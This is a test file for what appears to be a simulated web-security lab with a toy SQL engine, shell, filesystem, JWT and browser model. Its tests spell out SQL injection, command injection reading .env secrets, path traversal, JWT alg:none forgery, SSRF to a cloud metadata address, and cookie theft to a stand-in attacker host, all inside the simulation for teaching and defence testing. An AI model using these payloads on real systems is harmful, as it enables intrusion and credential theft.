import { createHash, createHmac } from "node:crypto";
import { describe, expect, it } from "vitest";
import { MiniDb, SqlError, analyzeSql } from "./miniSql";
import {
  parseCommandLine,
  shellExec,
  shellExecFile,
  type ShellEnv,
} from "./miniShell";
import {
  base64UrlDecode,
  base64UrlEncode,
  hmacSha256Hex,
  sha256Hex,
} from "./sha256";
import { VirtualFs, normalizePath, resolvePath } from "./virtualFs";
import { World, jwtDecode, jwtSign, jwtVerify, siteOf } from "./world";

describe("sha256", () => {
  it.each(["", "abc", "日本語の文字列", "a".repeat(200)])(
    "Node.jsのcryptoと一致する: %s",
    (text) => {
      expect(sha256Hex(text)).toBe(
        createHash("sha256").update(text).digest("hex"),
      );
      expect(hmacSha256Hex("鍵", text)).toBe(
        createHmac("sha256", "鍵").update(text).digest("hex"),
      );
      expect(hmacSha256Hex("k".repeat(100), text)).toBe(
        createHmac("sha256", "k".repeat(100)).update(text).digest("hex"),
      );
    },
  );

  it("Base64URLを往復できる", () => {
    for (const text of ["", "a", "ab", "abc", '{"alg":"HS256"}', "日本語"]) {
      expect(base64UrlDecode(base64UrlEncode(text))).toBe(text);
      expect(base64UrlEncode(text)).toBe(
        Buffer.from(text).toString("base64url"),
      );
    }
  });
});

describe("miniSql", () => {
  const db = () =>
    new MiniDb({
      users: [
        { id: 1, name: "admin", password: "s3cret", role: "admin" },
        { id: 2, name: "alice", password: "pw", role: "member" },
      ],
      products: [
        { name: "ノート", price: 480 },
        { name: "ペン", price: 120 },
      ],
    });

  it("WHEREで絞り込める", () => {
    expect(db().query("SELECT name FROM users WHERE id = 2").rows).toEqual([
      { name: "alice" },
    ]);
    expect(
      db().query("SELECT * FROM users WHERE name = 'alice' AND password = 'pw'")
        .rows,
    ).toHaveLength(1);
    expect(
      db().query("SELECT * FROM users WHERE name = 'alice' AND password = 'x'")
        .rows,
    ).toHaveLength(0);
  });

  it("入力をつなぐと、' で文字列が閉じて条件が変わる", () => {
    const name = "' OR '1'='1' -- ";
    const sql = `SELECT * FROM users WHERE name = '${name}' AND password = 'x'`;
    expect(db().query(sql).rows).toHaveLength(2);
    expect(analyzeSql(sql, [name]).injected).toBe(true);
  });

  it("プレースホルダで渡した値は構文にならない", () => {
    const name = "' OR '1'='1' -- ";
    expect(
      db().query("SELECT * FROM users WHERE name = ? AND password = ?", [
        name,
        "x",
      ]).rows,
    ).toHaveLength(0);
    expect(
      analyzeSql("SELECT * FROM users WHERE name = ?", [name]).injected,
    ).toBe(false);
  });

  it("値のままの入力はinjectedにならない", () => {
    expect(
      analyzeSql("SELECT * FROM users WHERE name = 'alice'", ["alice"])
        .injected,
    ).toBe(false);
    expect(analyzeSql("SELECT * FROM users WHERE id = 2", ["2"]).injected).toBe(
      false,
    );
    expect(
      analyzeSql("SELECT * FROM users WHERE id = 2 OR 1=1", ["2 OR 1=1"])
        .injected,
    ).toBe(true);
  });

  it("UNIONは列数が合わないとエラーになり、合えば別の表を足せる", () => {
    expect(() =>
      db().query(
        "SELECT name, price FROM products UNION SELECT name FROM users",
      ),
    ).toThrow(SqlError);
    const rows = db().query(
      "SELECT name, price FROM products WHERE name LIKE '%zzz%' UNION SELECT name, password FROM users",
    ).rows;
    expect(rows).toEqual([
      { name: "admin", price: "s3cret" },
      { name: "alice", price: "pw" },
    ]);
  });

  it("information_schemaで表と列の名前を引ける", () => {
    expect(
      db()
        .query("SELECT table_name FROM information_schema.tables")
        .rows.map((r) => r.table_name),
    ).toEqual(["users", "products"]);
    expect(
      db()
        .query(
          "SELECT column_name FROM information_schema.columns WHERE table_name = 'users'",
        )
        .rows.map((r) => r.column_name),
    ).toEqual(["id", "name", "password", "role"]);
  });

  it("ORDER BYの列番号が範囲外ならエラーになる（列数の探索）", () => {
    expect(
      db().query("SELECT name, price FROM products ORDER BY 2").rows[0].name,
    ).toBe("ペン");
    expect(() =>
      db().query("SELECT name, price FROM products ORDER BY 3"),
    ).toThrow(/範囲外/);
  });

  it("\\' のエスケープを、入力側の \\ で打ち消せる", () => {
    const escaped = "\\' OR 1=1 -- ".replace(/'/g, "\\'");
    const sql = `SELECT * FROM users WHERE name = '${escaped}' AND password = 'x'`;
    expect(db().query(sql).rows).toHaveLength(2);
  });

  it("既定では複数の文を実行しない", () => {
    expect(() => db().query("SELECT 1; DROP TABLE users")).toThrow(/1つ/);
    const d = db();
    d.query("SELECT 1; DROP TABLE users", [], { multi: true });
    expect(d.tableNames()).toEqual(["products"]);
  });

  it("INSERT / UPDATE / DELETEが動く", () => {
    const d = db();
    d.query(
      "INSERT INTO users (name, password, role) VALUES (?, ?, 'member')",
      ["carol", "x"],
    );
    expect(d.query("SELECT id FROM users WHERE name = 'carol'").rows).toEqual([
      { id: 3 },
    ]);
    expect(
      d.query("UPDATE users SET role = 'admin' WHERE name = 'carol'").changes,
    ).toBe(1);
    expect(d.query("DELETE FROM users WHERE role = 'admin'").changes).toBe(2);
    expect(d.query("SELECT COUNT(*) AS n FROM users").rows).toEqual([{ n: 1 }]);
  });

  it("WHEREのないDELETEは全行を消す", () => {
    const d = db();
    expect(d.query("DELETE FROM users").changes).toBe(2);
    expect(d.query("SELECT COUNT(*) AS n FROM users").rows).toEqual([{ n: 0 }]);
  });

  it("構文エラーは位置を添えて知らせる", () => {
    expect(() => db().query("SELECT * FROM users WHERE name = '''")).toThrow(
      /引用符が閉じていません/,
    );
    expect(() => db().query("SELECT * FROM nothing")).toThrow(/存在しません/);
  });
});

describe("miniShell", () => {
  const env = (): ShellEnv => ({
    fs: new VirtualFs({
      "/app/.env": "DB_PASSWORD=hunter2\n",
      "/app/public/index.html": "<h1>hi</h1>",
      "/etc/passwd": "root:x:0:0\n",
    }),
    env: { HOME: "/home/www-data", API_KEY: "sk-lab-123" },
    user: "www-data",
    hostname: "web-01",
  });

  it("; と && と | と $( ) を解釈する", () => {
    expect(
      shellExec("ping -c 1 shop.example; cat /app/.env", env()).stdout,
    ).toContain("DB_PASSWORD=hunter2");
    expect(shellExec("false && echo no", env()).stdout).toBe("");
    expect(shellExec("false || echo yes", env()).stdout).toBe("yes\n");
    expect(shellExec("cat /etc/passwd | wc -l", env()).stdout).toBe("1\n");
    expect(shellExec("echo $(whoami)", env()).stdout).toBe("www-data\n");
    expect(shellExec("echo `whoami`", env()).stdout).toBe("www-data\n");
    expect(shellExec("echo $API_KEY", env()).stdout).toBe("sk-lab-123\n");
  });

  it("単一引用符の中は解釈しない", () => {
    expect(shellExec("echo '$(whoami); id'", env()).stdout).toBe(
      "$(whoami); id\n",
    );
    expect(parseCommandLine("ping 'a; b'").commands).toHaveLength(1);
  });

  it("execFileは引数を文字のまま渡す", () => {
    const run = shellExecFile(
      "ping",
      ["-c", "1", "shop.example; cat /app/.env"],
      env(),
    );
    expect(run.commands).toHaveLength(1);
    expect(run.stdout).not.toContain("hunter2");
    expect(run.code).not.toBe(0);
  });

  it("実行した個々のコマンドを記録する", () => {
    const run = shellExec("ping -c 1 shop.example; cat /app/.env", env());
    expect(run.commands.map((c) => c.argv[0])).toEqual(["ping", "cat"]);
  });

  it("閉じていない引用符は構文エラーにする", () => {
    expect(shellExec("echo 'abc", env()).code).toBe(2);
  });
});

describe("virtualFs", () => {
  it("../ を解決する", () => {
    expect(normalizePath("/app/public/../../etc/passwd")).toBe("/etc/passwd");
    expect(resolvePath("/app", "public", "../../etc/passwd")).toBe(
      "/etc/passwd",
    );
    expect(resolvePath("/app", "/etc/passwd")).toBe("/etc/passwd");
    expect(normalizePath("/../../x")).toBe("/x");
  });
});

describe("JWT", () => {
  it("署名して検証できる", () => {
    const token = jwtSign({ sub: "alice", role: "member" }, "secret");
    expect(jwtVerify(token, "secret")).toEqual({
      sub: "alice",
      role: "member",
    });
    expect(() => jwtVerify(token, "other")).toThrow(/署名/);
  });

  it("alg: noneは、許可しない限り受け付けない", () => {
    const token = jwtSign({ sub: "admin" }, "", { alg: "none" });
    expect(jwtDecode(token).header.alg).toBe("none");
    expect(() => jwtVerify(token, "secret")).toThrow(/許可していない/);
    expect(
      jwtVerify(token, "secret", { algorithms: ["HS256", "none"] }),
    ).toEqual({ sub: "admin" });
  });
});

describe("World", () => {
  const scenario = {
    target: "https://shop.example",
    sites: [
      {
        origin: "https://shop.example",
        ip: "203.0.113.10",
        label: "標的",
        code: `
          app.get('/set', (req, res) => {
            res.cookie('strict', '1', { sameSite: 'Strict', secure: true });
            res.cookie('lax', '1', { sameSite: 'Lax', secure: true });
            res.cookie('none', '1', { sameSite: 'None', secure: true });
            res.cookie('unset', '1', {});
            res.cookie('bad', '1', { sameSite: 'None' });
            res.cookie('hidden', '1', { httpOnly: true });
            res.send('ok');
          });
          app.all('/echo', (req, res) => res.json({ cookies: req.cookies, headers: req.headers, body: req.body }));
          app.get('/count', (req, res) => { req.session.n = (req.session.n || 0) + 1; res.json({ n: req.session.n }); });
          app.get('/login', (req, res) => { req.session.regenerate(); req.session.userId = 1; res.redirect('/count'); });
          app.get('/fetch', (req, res) => { res.send(http.get(req.query.url).body); });
          app.get('/boom', (req, res) => { throw new Error('内部の詳細'); });
        `,
      },
      {
        origin: "https://evil.example",
        ip: "198.51.100.7",
        label: "攻撃者",
        attacker: true,
        code: "app.all('*', (req, res) => res.send('ok'));",
      },
      {
        origin: "http://169.254.169.254",
        ip: "169.254.169.254",
        label: "メタデータ",
        internal: true,
        code: "app.get('*', (req, res) => res.send('secret-token'));",
      },
    ],
  };
  const cookiesSent = (
    world: World,
    init: Parameters<World["browserRequest"]>[1],
  ) =>
    Object.keys(
      JSON.parse(world.browserRequest("victim", init).response.body).cookies,
    ).sort();

  it("サイトとオリジンを区別する", () => {
    expect(siteOf("https://shop.example/a")).toBe(
      siteOf("https://blog.shop.example/"),
    );
    expect(siteOf("https://shop.example/")).not.toBe(
      siteOf("https://evil.example/"),
    );
    expect(siteOf("https://shop.example/")).not.toBe(
      siteOf("http://shop.example/"),
    );
  });

  it("SameSiteに従ってCookieを付ける", () => {
    const world = new World(scenario, "");
    const set = world.browserRequest("victim", {
      url: "https://shop.example/set",
    });
    expect(set.entries[0].cookieWarnings.join()).toContain("bad");
    const echo = "https://shop.example/echo";
    // 同じサイトの中ではすべて付く
    expect(
      cookiesSent(world, { url: echo, initiator: "https://shop.example/" }),
    ).toEqual(["hidden", "lax", "none", "strict", "unset"]);
    // 別サイトからのリンク（トップレベルのGET）ではStrict以外が付く
    expect(
      cookiesSent(world, { url: echo, initiator: "https://evil.example/" }),
    ).toEqual(["hidden", "lax", "none", "unset"]);
    // 別サイトからのPOSTではNoneだけが付く
    expect(
      cookiesSent(world, {
        url: echo,
        method: "POST",
        body: { a: "1" },
        initiator: "https://evil.example/",
      }),
    ).toEqual(["none"]);
    // 別サイトのページに埋め込まれた画像やフレームでもNoneだけ
    expect(
      cookiesSent(world, {
        url: echo,
        kind: "subresource",
        initiator: "https://evil.example/",
      }),
    ).toEqual(["none"]);
    // アドレスバーへの直接入力ではすべて付く
    expect(cookiesSent(world, { url: echo })).toEqual([
      "hidden",
      "lax",
      "none",
      "strict",
      "unset",
    ]);
    expect(world.documentCookie("victim", echo)).not.toContain("hidden");
  });

  it("セッションを保ち、regenerateでIDが変わる", () => {
    const world = new World(scenario, "");
    world.browserRequest("attacker", { url: "https://shop.example/count" });
    const before = world
      .snapshot()
      .actors.attacker.cookies.find((c) => c.name === "sid")?.value;
    expect(
      JSON.parse(
        world.browserRequest("attacker", { url: "https://shop.example/count" })
          .response.body,
      ).n,
    ).toBe(2);
    const after = world.browserRequest("attacker", {
      url: "https://shop.example/login",
    });
    expect(after.url).toBe("https://shop.example/count");
    const sid = world
      .snapshot()
      .actors.attacker.cookies.find((c) => c.name === "sid")?.value;
    expect(sid).not.toBe(before);
    expect(
      world.snapshot().sites["https://shop.example"].sessions[sid as string]
        .userId,
    ).toBe(1);
    expect(
      world.snapshot().sites["https://shop.example"].sessions[before as string],
    ).toBeUndefined();
  });

  it("内部のサイトはブラウザから届かず、サーバーからは届く", () => {
    const world = new World(scenario, "");
    expect(
      world.browserRequest("attacker", { url: "http://169.254.169.254/latest" })
        .response.status,
    ).toBe(0);
    const viaServer = world.browserRequest("attacker", {
      url: `https://shop.example/fetch?url=${encodeURIComponent("http://169.254.169.254/latest")}`,
    });
    expect(viaServer.response.body).toBe("secret-token");
    expect(viaServer.entries[0].trace).toContainEqual(
      expect.objectContaining({ kind: "http", internal: true }),
    );
    // 10進数で書いたIPアドレスも同じ宛先に解決される
    const decimal = world.browserRequest("attacker", {
      url: `https://shop.example/fetch?url=${encodeURIComponent("http://2852039166/")}`,
    });
    expect(decimal.response.body).toBe("secret-token");
  });

  it("別オリジンへのfetchは、送られるが応答を読めない。JSONはプリフライトで止まる", () => {
    const world = new World(scenario, "");
    const simple = world.browserRequest("victim", {
      url: "https://shop.example/echo",
      method: "POST",
      body: { a: "1" },
      kind: "fetch",
      initiator: "https://evil.example/",
      credentials: "include",
    });
    expect(simple.response.status).toBe(200);
    expect(simple.corsError).toContain("応答を読む許可");
    const json = world.browserRequest("victim", {
      url: "https://shop.example/echo",
      method: "POST",
      body: '{"a":1}',
      headers: { "Content-Type": "application/json" },
      kind: "fetch",
      initiator: "https://evil.example/",
    });
    expect(json.entries).toHaveLength(1);
    expect(json.entries[0].request.method).toBe("OPTIONS");
    expect(json.corsError).toContain("プリフライト");
  });

  it("攻撃者のサイトに届いたリクエストを受信ログに残す", () => {
    const world = new World(scenario, "");
    world.browserRequest("victim", {
      url: "https://evil.example/collect?c=sid%3Dabc",
      kind: "subresource",
      initiator: "https://shop.example/board",
    });
    const log = world.snapshot().attackerLog;
    expect(log).toHaveLength(1);
    expect(log[0].query.c).toBe("sid=abc");
    expect(log[0].headers.referer).toBe("https://shop.example/");
  });

  it("例外の中身は、debugを有効にしない限り応答に出さない", () => {
    const world = new World(scenario, "");
    expect(
      world.browserRequest("attacker", { url: "https://shop.example/boom" })
        .response.body,
    ).not.toContain("内部の詳細");
    const debug = new World(scenario, "app.set('debug', true);");
    expect(
      debug.browserRequest("attacker", { url: "https://shop.example/boom" })
        .response.body,
    ).toContain("内部の詳細");
  });

  it("コードの構文エラーはcompileErrorとして報告する", () => {
    const world = new World(scenario, "app.get('/x', (req, res) => {");
    expect(world.snapshot().compileError).toBeTruthy();
    expect(
      world.browserRequest("attacker", { url: "https://shop.example/set" })
        .response.status,
    ).toBe(500);
  });

  it("攻撃用のスクリプトからリクエストを送れる", () => {
    const world = new World(scenario, "");
    const result = world.runScript(`
      for (let i = 0; i < 3; i++) {
        const r = send({ url: 'https://shop.example/echo', body: { n: i } });
        print(r.status, r.json().body.n);
      }
    `);
    expect(result.error).toBeUndefined();
    expect(result.output).toEqual(["200 0", "200 1", "200 2"]);
    expect(result.requests).toBe(3);
  });
});
